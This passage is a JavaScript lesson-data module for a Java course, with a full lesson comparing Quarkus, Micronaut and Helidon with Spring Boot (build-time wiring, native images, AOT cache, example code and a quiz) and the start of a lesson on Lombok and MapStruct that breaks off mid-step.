import { lesson } from '../mk.js';
export default {
'quarkus-micronaut-helidon': lesson({
  min: 24,
  learn: ['Say why these frameworks came into being', 'Explain dependency injection at build time', 'Read Quarkus and Micronaut code as a Spring developer', 'Know what a native image gives and takes', 'Place Helidon and MicroProfile', 'Decide with arguments whether a change pays off'],
  met: ['Question', 'Means', 'Trap'],
  boxes: [['spring', 'Spring Boot', 'gear', 'reflection at start'], ['quarkus', 'Quarkus', 'bolt', 'build-time augmentation'], ['micro', 'Micronaut', 'cut', 'annotation processor'], ['helidon', 'Helidon', 'layers', 'virtual threads, small']],
  extra: { mem: { k: 'chips', x: 500, y: 330, w: 860, l: 'WHEN IS THE WORK DONE?', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'The question', h: 'Why are there others when Spring can do everything?',
      p: ['Around 2017 Java moved into containers. A Spring Boot application of that time needed 5 to 15 seconds to start and 300 MB at rest. For an application server that runs for months that did not matter. For a pod that is moved every hour, or a function that wakes up for one request, it did.',
          '**Micronaut** (2018), **Quarkus** (2019, Red Hat) and **Helidon** (2018, Oracle) asked the same question: why does the application work out at **every start** what was already clear when it was **built**? Their answers have changed Spring too, which can now prepare much ahead of time. In the job market Spring dominates clearly; still, you should be able to read the others, and above all understand the idea behind them.'],
      c: ['key', 'The common idea: do the work once when building, not at every start.'], on: ['quarkus', 'micro', 'helidon'], dim: ['spring'], note: 'start: 5 s → 1 s → 0.05 s (native)', m: ['why others?', 'start and memory', '“Spring is dead”'] },
    { tag: 'THEORY', n: 'Classic start', h: 'What Spring does in its five seconds',
      p: ['At the start Spring looks through the classpath for annotated classes, reads their bytecode, evaluates hundreds of conditions of the auto-configuration (“is H2 there? is a DataSource bean missing?”), builds proxies with CGLIB and creates beans by reflection. All of it is flexible: another jar on the classpath, another behaviour.',
          'But a container image never changes after the build. The same scan gives the same result a thousand times. The first code tab shows both ways in small: a container that finds constructors by reflection, and one for which the wiring is already written out as ordinary code. The result is identical; what differs is when somebody thinks about it, and when an error is noticed.'],
      c: ['key', 'Reflection asks at run time, generated code already knows.'], on: ['spring'], o: { mem: { l: 'EVERY START', c: ['scan', 'read annotations', 'conditions', 'proxies', 'create beans'], hl: [0, 1, 2] } }, note: 'getDeclaredConstructors() …   vs   new OrderService(new Repo())', m: ['what takes time?', 'searching, not working', '“the JVM is slow”'] },
    { tag: 'CONCEPT', n: 'Micronaut', h: 'Micronaut: the annotation processor writes the wiring',
      p: ['**Micronaut** hooks into `javac`. For each bean its annotation processor generates a class (`$OrderService$Definition`) that knows the dependencies and calls the constructor directly. At run time there is no classpath scan, no reflection and no proxy made in memory. A missing dependency of many kinds is already reported by the compiler.',
          'For a Spring developer the code looks familiar: `@Controller`, `@Get`, `@Singleton`, `@Value`. Injection uses `jakarta.inject`. **Micronaut Data** goes the same way: from the method name `findByCustomer` the SQL is created during compilation, and a typing error in it is a compile error, not a surprise at the start. Micronaut 5 (May 2026) needs **Java 25**.'],
      c: ['key', 'Micronaut: javac produces the bean definitions. No reflection at run time.'], on: ['micro'], o: { mem: { l: 'javac', c: ['OrderService.java', '→ OrderService.class', '→ $OrderService$Definition.class'], hl: [2] } }, note: '@Controller("/orders") class … { @Get("/{id}") Order get(long id) }', m: ['who wires?', 'the compiler', 'CGLIB at the start'], v: 'Java 25+' },
    { tag: 'CONCEPT', n: 'Quarkus', h: 'Quarkus: finish starting during the build',
      p: ['**Quarkus** goes further. After compilation an **augmentation** phase runs: extensions read the bytecode index, evaluate configuration and annotations, and write bytecode that performs the start **directly**. Hibernate reads its entities in the build, for example, not at the start. That is why Quarkus uses **extensions** instead of plain libraries: each brings a part for the build and one for running.',
          'The programming model consists of standards: **CDI** (`@Inject`, `@ApplicationScoped`), **Jakarta REST** (`@Path`, `@GET`), JPA, plus MicroProfile for configuration and resilience. There is a compatibility layer for Spring annotations, helpful for a migration. Quarkus 4 (November 2026) needs Java 21, recommends 25, and stands on Vert.x 5 and Hibernate ORM 8.'],
      c: ['key', 'Quarkus = Jakarta standards + build-time start + extensions.'], on: ['quarkus'], v: 'Java 21+', o: { mem: { l: 'BUILD', c: ['compile', 'augment: config, CDI, JPA', 'run: only what is left'], hl: [1] } }, note: '@Path("/orders") class … { @Inject OrderService s; @GET @Path("/{id}") … }', m: ['what is special?', 'augmentation', 'any library works'] },
    { tag: 'CONCEPT', n: 'Dev mode', h: 'What developers love: save, reload, done',
      p: ['`quarkus dev` starts the application and watches the sources. Change a class, reload the browser, and the change is there in under a second, without a restart by hand. **Dev Services** start the matching container for each extension without configuration: if PostgreSQL is on the classpath and no URL is set, a database runs. Tests run continuously in the background.',
          'Much of this exists in Spring Boot as well: DevTools restarts, and since 3.1 there is support for Testcontainers and Docker Compose during development. The difference is in the feel: with Quarkus it is the basic principle, with Spring an addition. If you compare frameworks, include this working day. Ten seconds saved, sixty times a day, are worth more than a benchmark.'],
      c: ['tip', 'When evaluating, judge an ordinary working day, not only the start time.'], on: ['quarkus'], note: 'quarkus dev   → live reload, Dev UI, Dev Services, continuous testing', m: ['how does it feel?', 'live coding', 'comparing only ms'] },
    { tag: 'CONCEPT', n: 'Helidon', h: 'Helidon: small, and built on virtual threads',
      p: ['**Helidon** comes from Oracle. **Helidon SE** was a small library without magic: you build routes in code, there is no container for beans. **Helidon MP** implements MicroProfile with CDI. Its web server, **Níma**, was the first written from scratch for **virtual threads**: one thread per request, plain blocking code, no Netty below. The second code tab starts it and asks which thread is running.',
          'Since **Helidon 27** (autumn 2026) the version follows the JDK: 27 needs Java 27, 28 comes with JDK 28. For those who want a longer life there is the 4.x line for Java 21. That is attractive for teams that go along with each JDK. For the others it is a commitment you should know about before you start.'],
      c: ['key', 'Helidon: virtual threads from the ground up, little magic, close to the JDK.'], on: ['helidon'], v: 'Java 21+', note: 'WebServer.builder().routing(r -> r.get("/hello", (q, p) -> p.send("hi")))', m: ['which model?', '1 virtual thread per request', 'reactive chains'] },
    { tag: 'CONCEPT', n: 'MicroProfile', h: 'MicroProfile: the standard behind it',
      p: ['**Eclipse MicroProfile** defines what microservices need beyond Jakarta EE: **Config** (`@ConfigProperty`), **Fault Tolerance** (`@Retry`, `@CircuitBreaker`, `@Timeout`), **Health**, **JWT**, **REST Client**, **OpenAPI** and telemetry. Quarkus, Helidon MP, Open Liberty and Payara implement it.',
          'The translation is easy for you: `@ConfigProperty(name = "x")` = `@Value("${x}")`; `@Retry(maxRetries = 3)` = the annotation of the same name in Spring; `@Liveness` = a health indicator in the liveness group; `@RegisterRestClient` = `@HttpExchange`. The promise of standards is exchangeability. In practice nobody changes the server every year, but your knowledge stays valid longer than that of a product.'],
      table: [['Task', 'Spring', 'Quarkus / MicroProfile', 'Micronaut'], ['bean', '@Service', '@ApplicationScoped', '@Singleton'], ['inject', 'constructor', '@Inject / constructor', 'constructor'], ['REST', '@RestController, @GetMapping', '@Path, @GET', '@Controller, @Get'], ['value', '@Value("${x}")', '@ConfigProperty(name = "x")', '@Value("${x}")'], ['test', '@SpringBootTest', '@QuarkusTest', '@MicronautTest']],
      c: ['tip', 'Half an hour with this table, and you can read foreign code.'], on: ['quarkus', 'helidon', 'spring'], note: '@Inject @ConfigProperty(name = "shop.vat") int vat;', m: ['how to translate?', 'table', 'learning it all anew'] },
    { tag: 'THEORY', n: 'Native image', h: 'Native image: no JVM any more, with a closed world',
      p: ['**GraalVM Native Image** compiles the application to one executable file. It starts in 20 to 100 ms and needs perhaps 50 instead of 250 MB. For this it assumes a **closed world**: everything that may ever be called must be known when building. Reflection, dynamic proxies, resources and JNI have to be **registered**, or they fail at run time.',
          'The frameworks of this lesson supply most of the registrations; Spring Boot does too with its AOT engine. The price: a build of several minutes with many gigabytes of memory, less familiar tools for diagnosis, and at full load the throughput is often **lower** than on the JVM, because the JIT optimises with real profiles. Libraries that use reflection without metadata are the most frequent reason to give up.'],
      table: [['', 'JVM', 'Native image'], ['start', '1–5 s', '0.02–0.1 s'], ['memory at rest', '150–300 MB', '30–80 MB'], ['peak throughput', 'high (JIT)', 'often lower'], ['build', 'seconds', 'minutes'], ['reflection', 'free', 'must be registered']],
      c: ['warn', 'Native fits functions and tools that start often, not automatically each service.'], on: ['quarkus', 'micro'], bad: ['spring'], note: 'reflect-config.json, resource-config.json, proxies: all known at build time', m: ['worthwhile?', 'start often, live briefly', 'for throughput'] },
    { tag: 'VERSION', n: 'The JVM catches up', h: 'The gap is getting smaller: AOT cache and CRaC',
      p: ['Meanwhile the JDK itself has worked on the start. The **AOT cache** (JEP 483, 514, 515; from JDK 24, simple to use since 25) stores loaded and linked classes and method profiles from a training run. A Spring Boot application starts in about half the time, with nothing changed in the code and without a closed world.',
          'Beyond that there are snapshots: **CRaC** and SnapStart on Lambda freeze a warm process and wake it up in under a second. Spring supports all three routes: AOT processing, AOT cache, CRaC. So the argument “Spring starts too slowly” from 2019 has to be measured again today. For a service that is redeployed twice a week, three seconds more or less are of no importance anyway.'],
      c: ['tip', 'Try the AOT cache first: one flag instead of a new framework.'], on: ['spring'], v: 'JDK 25', note: 'java -XX:AOTCacheOutput=app.aot -jar shop.jar   then   java -XX:AOTCache=app.aot -jar shop.jar', m: ['is Spring slow?', 'measure again', 'numbers from 2019'] },
    { tag: 'PROBLEM', n: 'Hidden costs', h: 'Case: three seconds won, three months lost',
      p: ['A team moves a service with 40 classes from Spring to a leaner framework: two weeks, start 0.9 seconds, everyone is enthusiastic. The next one has 600 classes, uses Spring Batch, a company library with its own auto-configuration, Spring Security with SAML and an old reporting library that loads classes by name.',
          'For Batch there is no equal counterpart, the company library has to be written twice, SAML costs four weeks. After three months the project is stopped. Now there are two frameworks, two sets of templates for pipelines, two groups of specialists. The mistake was not the framework; it was to judge by the smallest service. Always try the **most difficult** one, and count what your company has built around Spring.'],
      c: ['warn', 'Judge by your most difficult service, not by “Hello World”.'], bad: ['quarkus', 'micro'], on: ['spring'], note: 'cost = code + libraries + templates + knowledge + recruitment', m: ['what does it cost?', 'everything around it', 'the first small service'] },
    { tag: 'TRADE-OFF', n: 'Comparison', h: 'The four side by side',
      p: ['**Spring Boot**: the largest ecosystem, an answer for every question, most jobs, most developers. **Quarkus**: Jakarta standards, the best developer experience, strong with Kubernetes and native, backed by Red Hat/IBM. **Micronaut**: small, compile-time everything, strong for functions and command-line tools, a foundation behind it. **Helidon**: very small, virtual threads, near to the newest JDK.',
          'All of them are good, tested in production and open source. Performance hardly decides: under real load, 90 % of the time goes to the database. What decides is who maintains the thing in five years, whether you find people, and whether your libraries are supported. Look at the release rhythm too: how long does an LTS version get fixes?'],
      table: [['', 'Spring Boot 4', 'Quarkus 4', 'Micronaut 5', 'Helidon 27'], ['Java', '17+', '21+', '25+', '27+'], ['DI', 'run time (AOT possible)', 'build time', 'compile time', 'build time'], ['API', 'own', 'Jakarta, MicroProfile', 'own + jakarta.inject', 'own, MicroProfile'], ['ecosystem', 'very large', 'large', 'medium', 'small']],
      c: ['key', 'Ecosystem and people decide more often than milliseconds.'], on: ['spring', 'quarkus', 'micro', 'helidon'], note: 'who maintains it in 2031?', m: ['which one?', 'people, libraries, support', 'benchmark'] },
    { tag: 'CONCEPT', n: 'The rest', h: 'Smaller ones you may meet',
      p: ['**Javalin** and **Spark** (the web framework) are thin layers over Jetty: ten lines for a REST service, ideal for tools and teaching. **Dropwizard** bundles proven libraries, a forerunner of Spring Boot. **Vert.x** is a reactive toolkit; the lesson on Netty shows it. **Play** and **Akka/Pekko** come from the Scala world. **Open Liberty**, **WildFly** and **Payara** are modern Jakarta EE servers.',
          'You need not learn them. It is enough to recognise the pattern: routes, handlers, injection, configuration, health. If you have understood Spring MVC and the IoC container, you will find your way in any of them within a day. And the JDK alone can do more than many think: `HttpServer`, virtual threads and records are enough for a small internal tool.'],
      c: ['tip', 'Look for five things in any framework: route, handler, bean, configuration, test.'], on: ['helidon'], dim: ['spring'], note: 'Javalin.create().get("/", ctx -> ctx.result("hi")).start(8080)', m: ['unknown framework?', 'find 5 patterns', 'panic'] },
    { tag: 'CASE', n: 'When to change', h: 'Case: where another framework really paid off',
      p: ['A payment company runs 120 small event functions on Lambda. With Spring: 4 seconds of cold start, 1 GB memory. The functions hardly use Spring, only configuration, JSON and two clients. The move to Quarkus with native images brings 0.2 seconds and 256 MB, and the bill falls to a third. The team has done one hard function first, for two weeks, including tests and pipeline.',
          'Its 14 normal services stay on Spring Boot: they run constantly, start twice a week, use Batch and Security. This is the usual sensible result: a **boundary** by type of task, two templates that are both maintained, and a written reason. What the company did not do: let each team choose freely. Five frameworks at 14 services are a burden for everyone who is on call.'],
      c: ['key', 'Functions and tools: lean framework. Long-running services: what the company knows.'], on: ['quarkus', 'spring'], note: '120 functions × 4 s cold start → 0.2 s; 14 services stay', m: ['when worthwhile?', 'many short lives', 'fashion'] },
    { tag: 'RECAP', n: 'In the interview', h: 'What you should be able to say',
      p: ['“Have you worked with Quarkus?” An honest answer can be strong: “Not in production. I know the idea: CDI and Jakarta REST, with the work moved from the start to the build. With my knowledge of Spring I would need a week or two.” Then explain the difference between reflection and generated code with an example. That shows you understand frameworks and not only use them.',
          'The second usual question: “Would you choose Spring or Quarkus for a new project?” Answer with criteria: team, libraries, type of load, support, then a recommendation, then what would change your mind. The table gives you the sentences.'],
      table: [['Topic', 'Sentence'], ['common idea', 'work moves from start to build'], ['Micronaut', 'annotation processor generates bean definitions'], ['Quarkus', 'augmentation, extensions, Jakarta standards'], ['Helidon', 'virtual threads, follows the JDK'], ['native', 'closed world: fast start, long build, less peak'], ['Spring today', 'AOT, AOT cache, CRaC'], ['choice', 'ecosystem and people first']],
      c: ['key', 'Know one framework in depth and the idea behind all.'], on: ['spring', 'quarkus', 'micro', 'helidon'], note: 'principle > product', m: ['which question comes?', 'why and when', 'listing features'] },
  ],
  code: { title: 'JAVA', name: 'WiringTwice.java', src: `import java.lang.annotation.*;
import java.lang.reflect.*;
import java.util.*;

public class WiringTwice {
    @Retention(RetentionPolicy.RUNTIME) @interface Bean { }

    @Bean static class Repo { String find(int id) { return "order " + id; } }
    @Bean static class Mail { }
    @Bean static class OrderService {
        final Repo repo;
        OrderService(Repo repo, Mail mail) { this.repo = repo; }
    }
    static class Clock { }                                 // forgotten: no @Bean
    @Bean static class Report { Report(Clock clock) { } }

    // Way 1 (Spring's classic way): find out at run time what is needed
    static class ReflectionContainer {
        final Map<Class<?>, Object> beans = new HashMap<>(); int questions;
        final Set<Class<?>> known = new HashSet<>();
        ReflectionContainer(Class<?>... classpath) {
            for (Class<?> c : classpath) { questions++; if (c.isAnnotationPresent(Bean.class)) known.add(c); }
        }
        <T> T get(Class<T> type) {
            if (!known.contains(type)) throw new NoSuchElementException("no bean of type " + type.getSimpleName());
            Object b = beans.get(type);
            if (b == null) {
                try {
                    questions++;
                    Constructor<?> c = type.getDeclaredConstructors()[0];
                    Object[] args = new Object[c.getParameterCount()];
                    for (int i = 0; i < args.length; i++) { questions++; args[i] = get(c.getParameterTypes()[i]); }
                    beans.put(type, b = c.newInstance(args));
                } catch (ReflectiveOperationException e) { throw new IllegalStateException(e); }
            }
            return type.cast(b);
        }
    }

    // Way 2 (Micronaut, Quarkus): this class would be GENERATED while building
    static class GeneratedContainer {
        private Repo repo; private Mail mail; private OrderService orders;
        Repo repo() { return repo == null ? repo = new Repo() : repo; }
        Mail mail() { return mail == null ? mail = new Mail() : mail; }
        OrderService orders() { return orders == null ? orders = new OrderService(repo(), mail()) : orders; }
        // Report report() { return new Report(clock()); }   // the generator would stop the build here: no Clock
    }

    public static void main(String[] args) {
        ReflectionContainer r = new ReflectionContainer(Repo.class, Mail.class, OrderService.class, Clock.class, Report.class);
        System.out.println(r.get(OrderService.class).repo.find(7) + ", questions asked at run time: " + r.questions);
        System.out.println("same instance: " + (r.get(Repo.class) == r.get(OrderService.class).repo));
        System.out.println(new GeneratedContainer().orders().repo.find(7) + ", questions asked at run time: 0");
        try { r.get(Report.class); }
        catch (NoSuchElementException e) { System.out.println("noticed only now: " + e.getMessage()); }
    }
}`, out: `order 7, questions asked at run time: 10
same instance: true
order 7, questions asked at run time: 0
noticed only now: no bean of type Clock` },
  codes: [
    { title: 'JAVA', name: 'HelidonHello.java', lib: 'Helidon SE 4.5', src: `import io.helidon.webserver.WebServer;
import java.net.URI;
import java.net.http.*;

public class HelidonHello {
    public static void main(String[] args) throws Exception {
        WebServer server = WebServer.builder().host("127.0.0.1").port(0)
            .routing(r -> r
                .get("/hello/{name}", (req, res) -> res.send("Hello " + req.path().pathParameters().get("name")
                    + ", virtual thread: " + Thread.currentThread().isVirtual()))
                .get("/slow", (req, res) -> { Thread.sleep(200); res.send("blocking is fine here"); }))
            .build().start();

        HttpClient client = HttpClient.newHttpClient();
        for (String path : new String[] {"/hello/Ana", "/slow", "/nothing"}) {
            HttpResponse<String> r = client.send(HttpRequest.newBuilder(URI.create("http://127.0.0.1:" + server.port() + path)).build(),
                HttpResponse.BodyHandlers.ofString());
            System.out.println(r.statusCode() + " " + r.body());
        }
        server.stop();
        System.exit(0);
    }
}`, out: `There is no Helidon logging implementation on classpath, skipping log configuration.
200 Hello Ana, virtual thread: true
200 blocking is fine here
404 Endpoint not found`, note: 'No container, no annotations: routes are ordinary code.' },
    { title: 'JAVA', name: 'OrderResource.java (Quarkus)', norun: true, src: `package shop;

import jakarta.enterprise.context.ApplicationScoped;
import jakarta.inject.Inject;
import jakarta.transaction.Transactional;
import jakarta.ws.rs.*;
import org.eclipse.microprofile.config.inject.ConfigProperty;
import org.eclipse.microprofile.faulttolerance.*;

@Path("/orders")
public class OrderResource {
    @Inject OrderService service;                                  // CDI instead of @Autowired

    @GET @Path("/{id}")
    public OrderView get(@PathParam("id") long id) {
        return service.find(id).orElseThrow(NotFoundException::new); // becomes 404
    }
}

@ApplicationScoped                                                 // = @Service
class OrderService {
    @ConfigProperty(name = "shop.vat", defaultValue = "19") int vat; // = @Value("\${shop.vat:19}")

    @Transactional
    public java.util.Optional<OrderView> find(long id) { return java.util.Optional.of(new OrderView(id, vat)); }

    @Retry(maxRetries = 2) @Timeout(500) @Fallback(fallbackMethod = "unknown")
    public String rating(String product) { throw new IllegalStateException("partner is down"); }
    String unknown(String product) { return "no rating"; }
}

record OrderView(long id, int vat) { }` },
    { title: 'JAVA', name: 'OrderController.java (Micronaut)', norun: true, src: `package shop;

import io.micronaut.context.annotation.Value;
import io.micronaut.data.jdbc.annotation.JdbcRepository;
import io.micronaut.data.model.query.builder.sql.Dialect;
import io.micronaut.data.repository.CrudRepository;
import io.micronaut.http.annotation.*;
import java.util.List;

@Controller("/orders")
public class OrderController {
    private final OrderRepository orders;
    private final int vat;
    OrderController(OrderRepository orders, @Value("\${shop.vat:19}") int vat) { this.orders = orders; this.vat = vat; }

    @Get("/of/{customer}")
    List<Order> of(String customer) { return orders.findByCustomer(customer); }
}

@JdbcRepository(dialect = Dialect.POSTGRES)
interface OrderRepository extends CrudRepository<Order, Long> {
    List<Order> findByCustomer(String customer);   // SQL is generated by javac; a typing error does not compile
}` },
  ],
  quiz: [
    ['What do Quarkus and Micronaut do differently from classic Spring?', ['They have no dependency injection', 'They move wiring work from the start to the build', 'They need no JVM', 'They forbid annotations'], 1, 'So less scanning and reflection at run time.'],
    ['What is the “closed world” of a native image?', ['No internet', 'Only one class', 'Everything reachable must be known when building', 'Only Linux'], 2, 'Reflection must therefore be registered.'],
    ['Which service profits most from a native image?', ['A function that starts often and lives briefly', 'A service at full load for months', 'A nightly batch of six hours', 'An application server'], 0, 'At long full load the JIT is usually ahead.'],
  ],
  cheat: ['Idea: wire at build time instead of at each start.', 'Micronaut: annotation processor → bean definitions; Java 25+.', 'Quarkus: augmentation, extensions, CDI + Jakarta REST, dev mode; Java 21+.', 'Helidon: virtual threads, small; version = JDK since 27.', 'MicroProfile: Config, Fault Tolerance, Health, JWT, REST Client.', 'Native: start in ms, little memory, long build, closed world, less peak.', 'Spring: AOT processing, AOT cache (JDK 25), CRaC.', 'Decide by people, libraries, support; test the hardest service.'],
}),
'lombok-mapstruct': lesson({
  min: 23,
  learn: ['Explain what Lombok does to your class during compilation', 'Use the harmless annotations and avoid the dangerous ones', 'Decide between a record and Lombok', 'Generate mappers with MapStruct and read what is generated', 'Make forgotten fields a compile error', 'Set up both processors so that they work together'],
  met: ['Annotation', 'Generates', 'Watch out'],
  boxes: [['src', 'Your source', 'doc', '10 lines'], ['javac', 'javac + processors', 'gear', 'Lombok, MapStruct'], ['cls', 'Class file', 'code', 'getters, builder, mapper'], ['jpa', 'JPA entity', 'db', 'special rules']],
  extra: { mem: { k: 'chips', x: 500, y: 330, w: 860, l: 'WHAT ENDS UP IN THE CLASS', c: ['—'] } },
  steps: [
    { tag: 'SETUP', n: 'Boilerplate', h: 'Ten fields, a hundred and twenty lines',
      p: ['A classic Java class with ten fields needs ten getters, ten setters, `equals`, `hashCode`, `toString`, and perhaps a builder. An IDE writes that in seconds, but everyone has to **read** it for years, and with the eleventh field somebody forgets `equals`. Then there are the mappers: `dto.setName(entity.getName())`, thirty times.',
          '**Lombok** removes the first type of routine, **MapStruct** the second. Both work as annotation processors while compiling; at run time there is neither reflection nor a library. You will find Lombok in most Spring projects of recent years, and in some others an explicit ban. You should know both sides.'],
      c: ['key', 'Both tools write code during compilation. At run time it is ordinary Java.'], on: ['src', 'javac', 'cls'], note: '@Data class Point { int x; int y; }', m: ['what for?', 'repeated code', 'magic at run time'] },
    { tag: 'THEORY', n: 'How Lombok works', h: 'Lombok changes the class itself',
      p: ['A normal annotation processor may only create **new** files. Lombok does more: it reaches into the syntax tree of the compiler and adds methods to **your** class. There is no official interface for this; Lombok uses internals of `javac` and of the Eclipse compiler.',
          'Two consequences. Each new JDK can break Lombok, so an update of the JDK often starts with an update of Lombok. And the IDE has to know Lombok, or it shows red where the build is green (IntelliJ includes support). With `delombok` you can have the generated source written out, and `javap` shows the methods. That is also the way out, should a project want to get rid of it.'],
      c: ['warn', 'New JDK → first look for a Lombok version that supports it.'], on: ['javac'], bad: ['src'], note: 'javac internals ← Lombok        official API ← MapStruct', m: ['how?', 'changes the syntax tree', 'reflection'] },
    { tag: 'CONCEPT', n: 'The harmless ones', h: '@Getter, @RequiredArgsConstructor, @Slf4j',
      p: ['Three annotations cause hardly any discussion. `@Getter` (on the class or on single fields) generates getters. `@RequiredArgsConstructor` generates a constructor for all `final` fields: exactly what constructor injection in Spring needs. `@Slf4j` adds `private static final Logger log`.',
          'A service then consists of two lines of header and its logic. One detail: if you need `@Value` or `@Qualifier` on a constructor parameter, Lombok does not copy the annotation of the field by itself; it has to be listed in `lombok.config` (`lombok.copyableAnnotations += …`). Otherwise Spring takes the wrong bean or finds none. In that case writing the constructor by hand is clearer.'],
      c: ['key', 'Service: @Slf4j + @RequiredArgsConstructor + final fields.'], on: ['src', 'cls'], o: { mem: { l: 'CLASS', c: ['private final Repo repo', '+ OrderService(Repo repo)', '+ static final Logger log'], hl: [1, 2] } }, note: '@Service @RequiredArgsConstructor class OrderService { private final Repo repo; }', m: ['which ones?', 'getter, constructor, log', '@Qualifier is not copied'] },
    { tag: 'CONCEPT', n: '@Data', h: '@Data: convenient, and more than you wanted',
      p: ['`@Data` = `@Getter` + `@Setter` + `@ToString` + `@EqualsAndHashCode` + `@RequiredArgsConstructor`. For a simple, mutable transfer object that is fine. But it gives every field a setter and makes **all** fields part of `equals` and `hashCode`.',
          'The first tab shows what follows: an object sits in a `HashSet`, a setter changes it, and the set no longer finds it. The object is in there, only in the wrong bucket. With inheritance there is another trap: `equals` ignores the fields of the parent class, unless you set `callSuper = true`. Lombok warns about this; many projects ignore the warning.'],
      c: ['warn', '@Data in a HashSet or as a key: change a field and the object is lost.'], on: ['cls'], bad: ['src'], o: { mem: { l: 'HASHSET', c: ['bucket 7: Tag(name=new)', 'search in bucket 3', 'contains → false'], hl: [2] } }, note: 'set.add(t); t.setName("new"); set.contains(t) → false', m: ['what does it give?', 'getters to hashCode', 'mutable keys'] },
    { tag: 'CASE', n: '@Data on entities', h: 'Case: one annotation takes down the order page',
      p: ['`Order` has a list of `Item`, `Item` has a reference back to `Order`. Both are JPA entities with `@Data`. Someone writes `log.debug("saving {}", order)`. `toString` of the order calls `toString` of each item, that calls the order’s: `StackOverflowError`. The same happens with `hashCode` as soon as an item enters a `Set`.',
          'Even without a cycle there is damage: `toString` touches lazy collections and triggers SQL, or a `LazyInitializationException` outside of the transaction. And `hashCode` over the generated id changes when saving. For entities therefore: `@Getter`, `@Setter` where needed, `@ToString(onlyExplicitlyIncluded = true)`, and `equals`/`hashCode` written by hand based on the id.'],
      c: ['warn', 'Never @Data on JPA entities.'], bad: ['jpa'], on: ['cls'], o: { mem: { l: 'STACK', c: ['Order.toString', 'Item.toString', 'Order.toString', 'Item.toString …'], hl: [2, 3] } }, note: 'Order → items → order → items → …   StackOverflowError', m: ['on entities?', 'no', 'cycle + lazy loading'] },
    { tag: 'CONCEPT', n: '@Builder', h: '@Builder: readable creation with a few corners',
      p: ['`@Builder` generates a nested builder: `Order.builder().customer("Ana").item("Pen").build()`. `@Singular` on a collection gives single additions and an unmodifiable result. `toBuilder = true` allows changed copies.',
          'Three corners. A field with an initial value (`int priority = 3`) gets **0** in the builder, unless `@Builder.Default` stands there; the compiler warns. Required fields are not checked: a forgotten `customer` is `null`, unless `@NonNull` is on it. And with inheritance you need `@SuperBuilder` in all classes. A builder is worthwhile from about five parameters, or with many optional ones, or in tests.'],
      c: ['tip', 'Builder: @Builder.Default for initial values, @NonNull for required ones.'], on: ['cls'], o: { mem: { l: 'BUILDER', c: ['.customer("Ana")', '.item("Pen")', '.item("Book")', '.build()'], hl: [3] } }, note: 'priority = 3 without @Builder.Default → 0', m: ['worthwhile when?', '≥ 5 or optional', 'default values lost'] },
    { tag: 'TRADE-OFF', n: 'Records', h: 'What do we still need Lombok for, now that there are records?',
      p: ['A **record** gives constructor, accessors, `equals`, `hashCode` and `toString` as part of the language: immutable, understood by every tool, usable in pattern matching. For DTOs, value objects, keys, configuration and events it is the first choice, and `@Data`/`@Value` are out of place there.',
          'What remains for Lombok: constructors for services, the logger, builders (also on records), and getters and setters for entities, which cannot be records. For new projects ask whether three annotations justify a tool that hooks into the compiler. For old projects ask the other way round: tidying up is worthwhile only where you work anyway. IntelliJ converts `@Value` classes to records with a click.'],
      table: [['Need', 'Choice'], ['DTO, value, key, event', 'record'], ['JPA entity', 'class, @Getter/@Setter possible'], ['service constructor', '@RequiredArgsConstructor or by hand'], ['many optional values', '@Builder (also on a record)'], ['logger', '@Slf4j or one line']],
      c: ['key', 'Data → record. Lombok for the rest, if at all.'], on: ['src'], v: 'Java 16+', dim: ['javac'], note: 'record Point(int x, int y) { }', m: ['record or Lombok?', 'record for data', 'entities as records'] },
    { tag: 'CONCEPT', n: 'Rules', h: 'Agreeing on which parts are allowed',
      p: ['Lombok can do more than is good. `@SneakyThrows` throws checked exceptions without declaring them: the caller learns nothing. `@Cleanup` replaces try-with-resources, `val` replaces `var`: both are now part of the language. `@Synchronized`, `@With`, `@Accessors(fluent = true)` are matters of taste, and frameworks which expect `getX` stumble over the latter.',
          'A file `lombok.config` in the root directory makes rules enforceable: `lombok.data.flagUsage = warning`, `lombok.sneakyThrows.flagUsage = error`. Set `lombok.addLombokGeneratedAnnotation = true` too: then JaCoCo and SonarQube leave generated methods out of the coverage. A team with five allowed annotations and a config file has no more discussions about Lombok.'],
      c: ['tip', 'lombok.config: forbid what you do not want, mark what is generated.'], on: ['src', 'javac'], note: 'lombok.sneakyThrows.flagUsage = error', m: ['which rules?', 'lombok.config', '@SneakyThrows'] },
    { tag: 'CONCEPT', n: 'MapStruct', h: 'MapStruct: you describe, the compiler writes',
      p: ['You write an interface with `@Mapper` and methods such as `OrderDto toDto(Order order)`. During compilation MapStruct creates `OrderMapperImpl` with ordinary assignments: `customer = order.getCustomer()`. Fields with equal names are matched automatically, usual types are converted, lists and nested objects are handled, records and builders supported.',
          'Look at the generated class once under `target/generated-sources`. It is surprisingly plain, you can debug it, and it is as quick as handwritten code. That is the difference from **ModelMapper** and Dozer, which look for matching names by reflection at run time, are slow and fail silently: rename a field and it becomes `null` without a sound.'],
      c: ['key', 'Mapping as generated code: quick, debuggable, checked by the compiler.'], on: ['javac', 'cls'], o: { mem: { l: 'GENERATED', c: ['customer = order.getCustomer()', 'total = order.getTotal()', 'return new OrderDto(customer, total)'], hl: [2] } }, note: '@Mapper interface OrderMapper { OrderDto toDto(Order o); }', m: ['how does it map?', 'generated assignments', 'reflection (ModelMapper)'] },
    { tag: 'CONCEPT', n: '@Mapping', h: 'When names and types differ',
      p: ['`@Mapping(source = "customer.name", target = "customerName")` reads a nested value; null on the way is checked. `constant = "EUR"` sets a fixed value, `defaultValue` applies with null, `ignore = true` leaves out deliberately. For your own conversion write a `default` method in the interface: MapStruct uses it by itself wherever the types match.',
          'Avoid `expression = "java(…)"`: that is code in a string, which no IDE renames. If a mapping needs more than two of these, or even a repository, it is no longer a mapping but logic, and belongs into a service. The best mapper is boring.'],
      table: [['Task', 'Means'], ['other name', 'source / target'], ['nested', 'source = "customer.name"'], ['fixed value', 'constant'], ['deliberately not', 'ignore = true'], ['own conversion', 'default method'], ['several with the same types', '@Named + qualifiedByName']],
      c: ['tip', 'Prefer a default method to an expression in a string.'], on: ['src', 'javac'], note: '@Mapping(source = "customer.name", target = "customerName")', m: ['different names?', 'source → target', 'expression = "java(…)"'] },
    { tag: 'PROBLEM', n: 'The forgotten field', h: 'unmappedTargetPolicy = ERROR, or the field stays empty',
      p: ['The DTO gets a new field `deliveryDate`; the entity calls it `shippingDate`. By default MapStruct writes a **warning** in the build, among 200 others. In production the customers see an empty date. Nobody notices for a week, since nothing failed.',
